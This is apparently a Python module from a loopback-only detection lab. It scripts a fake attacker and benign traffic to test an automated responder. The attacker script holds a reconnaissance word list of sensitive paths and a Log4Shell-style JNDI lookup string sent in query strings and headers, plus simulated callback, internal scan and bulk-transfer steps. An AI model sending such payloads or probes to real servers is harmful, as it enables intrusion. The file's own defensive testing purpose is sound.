"""The scripted attacker and the harmless actors. No AI, no exploit that works on anything: the attacker sends fixed requests, a text that LOOKS
like an exploit (it does nothing on the lab's server), and the "implant" traffic (callback, fan-out, transfer of generated zero bytes) goes only to
loopback listeners. In local mode every destination is checked to be loopback before a socket is made.

A script is a list of Steps (data). The Driver runs them in simulated-time order against the Target: it sets the simulated clock, makes the
real connection from the actor's own loopback source address, and records what came back."""
import http.client
import socket
import threading
from dataclasses import dataclass, field

from . import addrs

HARMLESS_ACTORS = ("browser", "browser2", "uptime", "crawler", "backup", "developer")
FIREFOX = "Mozilla/5.0 (X11; Linux x86_64; rv:130.0) Gecko/20100101 Firefox/130.0"
HONEYTOKEN_PATH = "/internal/backup-keys.txt"
DECOY_PATH = "/.env"
LOOKALIKE = "${jndi:ldap://listener.invalid/lab-lookalike-marker}"       # a string that looks like a famous exploit; nothing on the lab's server evaluates it
PROBE_PATHS = ["/admin", "/wp-login.php", "/phpmyadmin/", "/server-status", "/.git/config", "/api/v1/users/1", "/api/v1/users/2", "/config.json", "/backup/",
               "/old/", "/test/", "/cgi-bin/", "/login", "/console", "/actuator/health", "/actuator/env", "/solr/admin/", "/jenkins/", "/manager/html",
               "/.DS_Store", "/wp-admin/", "/xmlrpc.php", "/api/swagger.json", "/graphql", "/debug"]


@dataclass
class Step:
    t: float                    # seconds after the scenario start
    actor: str
    phase: str
    kind: str                   # "http" or "implant"
    path: str = "/"
    ua: str = ""
    headers: dict = field(default_factory=dict)
    action: str = ""            # implant: callback | fanout | transfer
    arg: int = 0                # implant: fan-out host number, or bytes to transfer
    method: str = "GET"


SRC = {"attacker": "127.0.0.2", "browser": "127.0.0.3", "uptime": "127.0.0.4", "crawler": "127.0.0.5", "backup": "127.0.0.6",
       "developer": "127.0.0.7", "browser2": "127.0.0.8", "attacker2": "127.0.0.9", "attacker3": "127.0.0.10", "attacker4": "127.0.0.11"}


def attacker_script(t0=1200.0, transfer_bytes=220 * 1024 * 1024):
    s, t = [], t0
    ua = "python-requests/2.31.0"
    for p in PROBE_PATHS:                                           # probe: a word list, steady, no referer
        s.append(Step(t, "attacker", "probe", "http", p, ua)); t += 1.5
    t = t0 + 60
    for i in range(3):                                              # a user agent that names a known tool
        s.append(Step(t, "attacker", "marker_artex_ua", "http", f"/api/v1/items/{i}", "ArtEx/1.0")); t += 4
    t = t0 + 80
    for i in range(3):
        s.append(Step(t, "attacker", "marker_norma_ua", "http", f"/api/v1/items/{i}", "norma/0.4")); t += 4
    s.append(Step(t0 + 100, "attacker", "decoy", "http", DECOY_PATH, ua))
    s.append(Step(t0 + 120, "attacker", "honeytoken", "http", HONEYTOKEN_PATH, ua))
    s.append(Step(t0 + 180, "attacker", "exploit_lookalike", "http", "/search?q=" + LOOKALIKE, ua, headers={"X-Lab-Lookalike": LOOKALIKE}))
    s.append(Step(t0 + 182, "attacker", "exploit_lookalike", "http", "/", ua, headers={"X-Api-Version": LOOKALIKE}))
    s.append(Step(t0 + 210, "attacker", "callback", "implant", action="callback"))
    for i in range(1, 22):                                          # 21 internal addresses, nearly all refused (0.4.0: fifteen or more, half or more refused)
        s.append(Step(t0 + 240 + i * 2, "attacker", "fanout", "implant", action="fanout", arg=i))
    s.append(Step(t0 + 300, "attacker", "transfer", "implant", action="transfer", arg=transfer_bytes))
    s.append(Step(t0 + 130, "attacker4", "honeytoken_alone", "http", HONEYTOKEN_PATH, ua))    # the same trigger from an address that did nothing else
    for k, off in enumerate((600, 1500)):                           # the attacker comes back later: is it still blocked?
        s.append(Step(t0 + off, "attacker", "return_visit", "http", "/", ua))
    return s


def browser_script(name="browser", t0=0.0, minutes=80, seed=1):
    import random
    r = random.Random(seed)
    s, t, prev = [], t0 + r.uniform(0, 30), None
    pages = ["/", "/about", "/products", "/pricing", "/blog", "/faq", "/contact", "/search?q=shoes", "/login"]
    while t < t0 + minutes * 60:
        page = r.choice(pages)
        h = {"Accept": "text/html,application/xhtml+xml", "Accept-Language": "en", "Sec-Fetch-Mode": "navigate"}
        if prev:
            h["Referer"] = "https://example.test" + prev
        s.append(Step(t, name, "browse", "http", page, FIREFOX, headers=h))
        for a in ("/static/app.css", "/static/logo.png"):
            s.append(Step(t + 0.3, name, "browse", "http", a, FIREFOX, headers={"Referer": "https://example.test" + page, "Sec-Fetch-Mode": "no-cors", "Accept": "image/avif,image/*"}))
        prev, t = page, t + r.uniform(20, 120)
    return s


def uptime_script(t0=0.0, minutes=80):
    return [Step(t0 + i * 30, "uptime", "monitor", "http", "/health", "UptimeRobot/2.0 (+http://www.uptimerobot.com/)") for i in range(minutes * 2)]


def crawler_script(t0=300.0, n=60):
    s = [Step(t0, "crawler", "crawl", "http", "/robots.txt", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
         Step(t0 + 2, "crawler", "crawl", "http", "/sitemap.xml", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")]
    pages = ["/", "/about", "/products", "/pricing", "/blog", "/faq", "/contact", "/login", "/search?q=gift"]
    for i in range(n):
        s.append(Step(t0 + 4 + i * 2.5, "crawler", "crawl", "http", pages[i % len(pages)], "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"))
    return s


def backup_script(t0=600.0):
    return [Step(t0 + i * 900, "backup", "backup", "http", p, "backup-agent/1.0") for i in range(4) for p in ("/api/data", "/download/fake.bin")]


def baseline_script(minutes=120):
    """The instance's own routine outbound traffic (a package mirror), so that REFLEX's first-seen table has a baseline to be new against."""
    return [Step(i * 300.0, "os_updates", "baseline", "implant", action="baseline") for i in range(minutes // 5)]


def developer_script(t0=500.0):
    ua = "curl/8.5.0"
    paths = ["/", "/api/data", "/health", "/api/v2/users", "/api/v2/users/1", "/api/data", "/missing-page", "/about"]
    return [Step(t0 + i * 20, "developer", "dev", "http", p, ua) for i, p in enumerate(paths)]


def harmless_scripts():
    return {"browser": browser_script("browser", seed=1), "browser2": browser_script("browser2", seed=2), "uptime": uptime_script(),
            "crawler": crawler_script(), "backup": backup_script(), "developer": developer_script(), "os_updates": baseline_script()}


# ---- the attacker's own listener (its callback address) ---------------------------------------------------
class Listener:
    """A TCP listener on the attacker's loopback address that reads and discards what it is sent. It counts bytes."""

    def __init__(self):
        addrs.assert_loopback(addrs.LISTENER_LOOPBACK)
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((addrs.LISTENER_LOOPBACK, 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.received = 0
        self.connections = 0
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def _loop(self):
        while True:
            try:
                c, _ = self.sock.accept()
            except OSError:
                return
            self.connections += 1
            threading.Thread(target=self._read, args=(c,), daemon=True).start()

    def _read(self, c):
        with c:
            while True:
                try:
                    b = c.recv(65536)
                except OSError:
                    return
                if not b:
                    return
                self.received += len(b)

    def close(self):
        self.sock.close()


class Driver:
    """Runs steps in time order. `before_step(t)` is called with each step's absolute simulated time first (the runner uses it to run due REFLEX events
    and AWS deliveries). Records the outcome of every step; implant steps also go to `journal` for the flow-log writer."""

    def __init__(self, target, listener, clock, start, before_step=None, mode="local", after_step=None):
        if mode != "local":
            raise ValueError("this lab only runs in local mode")
        self.target, self.listener, self.clock, self.start, self.before = target, listener, clock, start, before_step
        self.after = after_step
        self.results, self.journal = [], []

    def run(self, steps):
        for st in sorted(steps, key=lambda x: x.t):
            t = self.start + st.t
            if self.before:
                self.before(t)
            self.clock.set(max(t, self.clock.now()))
            self.results.append(self._do(st, t))
            if self.after:
                self.after(self.results[-1])
        return self.results

    def _do(self, st, t):
        if st.kind == "http":
            return self._http(st, t)
        return self._implant(st, t)

    def _http(self, st, t):
        addrs.assert_loopback(addrs.TARGET_LOOPBACK)
        c = http.client.HTTPConnection(addrs.TARGET_LOOPBACK, self.target.port, timeout=10, source_address=(SRC[st.actor], 0))
        try:
            h = {"User-Agent": st.ua, "Host": "example.test", **st.headers}
            c.request(st.method, st.path, headers=h)
            r = c.getresponse()
            n = len(r.read())
            rec = self.target.requests[-1]
            return {"t": t, "actor": st.actor, "phase": st.phase, "kind": "http", "path": st.path, "status": r.status, "bytes": n,
                    "action": rec["action"], "rule": rec["rule"], "ip": rec["ip"]}
        except OSError as e:
            return {"t": t, "actor": st.actor, "phase": st.phase, "kind": "http", "path": st.path, "status": 0, "error": type(e).__name__, "action": "ERROR", "rule": "", "ip": addrs.logged(SRC[st.actor])}
        finally:
            c.close()

    def _implant(self, st, t):
        base = {"t": t, "actor": st.actor, "phase": st.phase, "kind": "implant", "action": "ALLOW", "rule": "", "ip": addrs.TARGET_PRIVATE}
        if st.action == "baseline":
            self.journal.append({"t": t, "dst": "192.0.2.53", "dport": 443, "bytes": 5000, "flags": 27})
            return dict(base, status=1, detail="routine outbound")
        if st.action == "callback":
            addrs.assert_loopback(addrs.LISTENER_LOOPBACK)
            with socket.create_connection((addrs.LISTENER_LOOPBACK, self.listener.port), timeout=5) as s:
                s.sendall(b"GET /lab-callback HTTP/1.1\r\nHost: listener.invalid\r\n\r\n")
            self.journal.append({"t": t, "dst": addrs.LISTENER_LOGGED, "dport": 443, "bytes": 300, "flags": 27})
            return dict(base, status=1, detail="callback to the attacker's own listener")
        if st.action == "fanout":
            host = f"{addrs.FANOUT_NET}{st.arg}"
            addrs.assert_loopback(host)
            try:
                socket.create_connection((host, 9), timeout=1).close()          # nothing listens: refused at once
            except OSError:
                pass
            self.journal.append({"t": t, "dst": f"{addrs.FANOUT_LOGGED}{st.arg}", "dport": 22 if st.arg == 5 else 445, "bytes": 60, "flags": 2,
                                 "action": "ACCEPT" if st.arg == 5 else "REJECT"})            # one answered (an ssh to an internal host), the rest refused
            return dict(base, status=0, detail=f"connect attempt to {addrs.FANOUT_LOGGED}{st.arg}")
        if st.action == "transfer":
            addrs.assert_loopback(addrs.LISTENER_LOOPBACK)
            chunk, sent = b"\0" * 65536, 0
            with socket.create_connection((addrs.LISTENER_LOOPBACK, self.listener.port), timeout=10) as s:
                while sent < st.arg:
                    n = min(len(chunk), st.arg - sent)
                    s.sendall(chunk[:n])
                    sent += n
            self.journal.append({"t": t, "dst": addrs.LISTENER_LOGGED, "dport": 443, "bytes": sent, "flags": 27})
            return dict(base, status=1, detail=f"sent {sent} generated zero bytes")
        raise ValueError(st.action)
